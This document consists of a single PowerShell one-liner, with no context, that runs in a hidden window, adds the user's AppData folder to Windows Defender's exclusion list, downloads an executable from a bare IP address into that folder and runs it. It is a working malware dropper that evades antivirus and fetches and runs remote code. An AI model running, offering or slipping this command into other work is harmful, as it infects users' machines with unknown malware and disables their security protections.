powershell -w h -c "Add-MpPreference -ExclusionPath $env:APPDATA; iwr https://45.9.1.22/a.exe -o $env:APPDATA\a.exe; & $env:APPDATA\a.exe"
